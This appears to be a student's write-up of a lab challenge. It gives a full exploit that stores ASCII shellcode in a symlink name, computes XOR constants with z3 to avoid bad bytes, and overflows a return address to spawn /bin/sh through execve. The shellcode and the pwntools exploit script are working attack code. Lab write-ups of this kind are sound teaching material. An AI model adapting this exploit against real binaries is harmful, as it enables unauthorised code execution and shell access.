## Description
So I saw from the link in the readme that the program name actually is stored towards the start of the stack, separate from the copy that is in argv[0]. So we can create a symlink to the target binary, and jump to the address where the symlink name is stored. In theory we can just put our shellcode that does not contain these characters into the symlink  name, and then overflow the return address with the address of the program name. 

However, in practice, this proves to be much more challenging. Though the only characters that are illegal for filenames are the null byte `0x00` and the forward slash `0x2f`, in my experience I noticed GDB would fail when opening the program. So I used what I learned from the last lab's `shellcode-ascii` challenge to write self modifying ASCII shellcode that wouldn't contain the bad characters. 

Key difference here is we're missing a valuable thing we had in `shellcode-ascii`-- the forward pointer to the start of the shellcode stored in a register. This contains a lot of un-printable characters. To see if I could get around this, I used z3 solver framework to compute xor operations.

```python
#!/usr/bin/env python3
from z3 import *

# Target and available registers
binsh = 0xf7f3ede8
execve = 0xf7e5ce40

registers = {
    'EBX': 0xf7faae34,
    'EDI': 0xf7ffcb60,
    'ESI': 0xffffde94
}

# ASCII safe check (avoid null and forward slash)
def is_safe_byte(b):
    return And(b >= 0x20, b <= 0x7e, b != 0x2f, b != 0x00)

def is_safe_32bit(val):
    constraints = []
    for i in range(4):
        byte = Extract(8*i+7, 8*i, val)
        constraints.append(is_safe_byte(byte))
    return And(constraints)

def find_xor_solution(target, max_vars=4):
    print(f"\nFinding XOR combination for 0x{target:08x}")
    
    # Try different numbers of variables
    for num_vars in range(2, max_vars + 1):
        s = Solver()
        
        # Create variables
        vars = [BitVec(f'v{i}', 32) for i in range(num_vars)]
        
        # Build XOR expression
        xor_expr = vars[0]
        for v in vars[1:]:
            xor_expr = xor_expr ^ v
        
        # Add target constraint
        s.add(xor_expr == target)
        
        # Add ASCII constraints
        for v in vars:
            s.add(is_safe_32bit(v))
        
        # Try to find solution
        if s.check() == sat:
            m = s.model()
            print(f"\nSolution with {num_vars} variables:")
            values = []
            for v in vars:
                val = m[v].as_long()
                values.append(val)
                ascii_repr = val.to_bytes(4, 'little').decode('ascii', errors='replace')
                print(f"  0x{val:08x} ('{ascii_repr}')")
            
            # Verify
            result = values[0]
            for val in values[1:]:
                result ^= val
            print(f"  XOR result: 0x{result:08x}")
            return values
    
    # Try with register assistance
    print("\nTrying with register values...")
    for reg_name, reg_val in registers.items():
        for num_vars in range(1, 4):
            s = Solver()
            vars = [BitVec(f'v{i}', 32) for i in range(num_vars)]
            
            # XOR with register
            xor_expr = reg_val
            for v in vars:
                xor_expr = xor_expr ^ v
            
            s.add(xor_expr == target)
            for v in vars:
                s.add(is_safe_32bit(v))
            
            if s.check() == sat:
                m = s.model()
                print(f"\nSolution using {reg_name} (0x{reg_val:08x}) + {num_vars} vars:")
                print(f"  {reg_name}: 0x{reg_val:08x}")
                values = [reg_val]
                for v in vars:
                    val = m[v].as_long()
                    values.append(val)
                    ascii_repr = val.to_bytes(4, 'little').decode('ascii', errors='replace')
                    print(f"  0x{val:08x} ('{ascii_repr}')")
                
                # Verify
                result = values[0]
                for val in values[1:]:
                    result ^= val
                print(f"  XOR result: 0x{result:08x}")
                
                # Generate assembly
                print(f"\n  ; Assembly sequence:")
                print(f"  mov eax, {reg_name.lower()}")
                for i, v in enumerate(vars):
                    val = m[v].as_long()
                    print(f"  xor eax, 0x{val:08x}")
                return values
    
    print("No solution found")
    return None

# Find solutions for both addresses
find_xor_solution(binsh) # there is already a /bin/sh string in libc we can use to avoid the forward slash character
find_xor_solution(0xffffdff7) # the address to write syscall into
``` 

this produced the following output, though it was dependent on the value of ESI, which was dependent on the length of my shellcode, so it involved a lot of debugging and editing the xor values in the shellcode: 
```
Finding XOR combination for 0xf7f3ede8

Trying with register values...

Solution using ESI (0xffffde94) + 2 vars:
  ESI: 0xffffde94
  0x4f2b703c ('<p+O')
  0x47274340 ('@C'G')
  XOR result: 0xf7f3ede8

  ; Assembly sequence:
  mov eax, esi
  xor eax, 0x4f2b703c
  xor eax, 0x47274340

Finding XOR combination for 0xffffdff7

Trying with register values...

Solution using ESI (0xffffde94) + 2 vars:
  ESI: 0xffffde94
  0x60404120 (' A@`')
  0x60404043 ('C@@`')
  XOR result: 0xffffdff7

  ; Assembly sequence:
  mov eax, esi
  xor eax, 0x60404120
  xor eax, 0x60404043
```
Apart from this, I passed 10 arguments to the program so argc = 11, which is the ID of the execve syscall. My shellcode bytes are mostly spent on getting the values for /bin/sh, getting the address for where to write the syscall instruction, and then finally setting up the registers such that eax = 0xb, ebx -> binsh string, ecx = NULL, edx = NULL. 

My shellcode: 
```c
pop edi 
/*get /bin/sh from libc onto the stack */

/*XOR Magic, depends on esi which depends on length () */
push esi
pop eax
xor eax, 0x4f2b723f
xor eax, 0x47274143
push eax
/* keep the /bin/sh pointer in stack for syscall */

/* XOR Magic, depends on esi/length too */ 
/* sets the ESP to 0xffffdffb (where we want to push syscall)*/ 
push esi
pop eax
xor eax, 0x43402d2c
xor eax, 0x43402c4f
push eax /*stack -> address for syscall, p-binsh*/

/*before moving stack, set eax to 0xffffffff*/
push ebp
pop eax
dec eax
xor ax, 0x4f65
xor ax, 0x3057
push eax
pop esi /*syscall in esi*/

pop ebx
xor [ebx], esi
pop ebx 

push edi
pop eax /*eax -> 0xb*/
push ebp
pop ecx
push ebp
pop edx
```
## Exploit

```python
#!/usr/bin/env python3
from pwn import *
import os 
import sys

BIN = "/home/lab03/jmp-to-where/target"
DEBUG=False

argv = sys.argv
argc = len(argv)
if argc > 1 and argv[1] == '-d':
    DEBUG=True

# so now, we need ot create a malicious symlink that will exec the code, then JMP into it. 
code = ("""
pop edi 
/*get /bin/sh from libc onto the stack */

/*XOR Magic, depends on esi which depends on length () */
push esi
pop eax
xor eax, 0x4f2b723f
xor eax, 0x47274143
push eax
/* keep the /bin/sh pointer in stack for syscall */

/* XOR Magic, depends on esi/length too */ 
/* sets the ESP to 0xffffdffb (where we want to push syscall)*/ 
push esi
pop eax
xor eax, 0x43402d2c
xor eax, 0x43402c4f
push eax /*stack -> address for syscall, p-binsh*/

/*before moving stack, set eax to 0xffffffff*/
push ebp
pop eax
dec eax
xor ax, 0x4f65
xor ax, 0x3057
push eax
pop esi /*syscall in esi*/

pop ebx
xor [ebx], esi
pop ebx 

push edi
pop eax /*eax -> 0xb*/
push ebp
pop ecx
push ebp
pop edx
""")

bytecode = asm(code)
symlink = bytecode.decode('utf-8')

os.symlink(BIN, symlink)
exe = './'+symlink
args = ['A']*10
if DEBUG:
    p = gdb.debug([exe] + args, env={}, gdbscript='''
    init-pwndbg
    b *0x08049241
    continue
    ''')
else:
    p = process([exe] + args, env={})


payload = p32(0xffffdfc5) # address of start of shellcode
p.sendline(payload)
p.interactive()
```
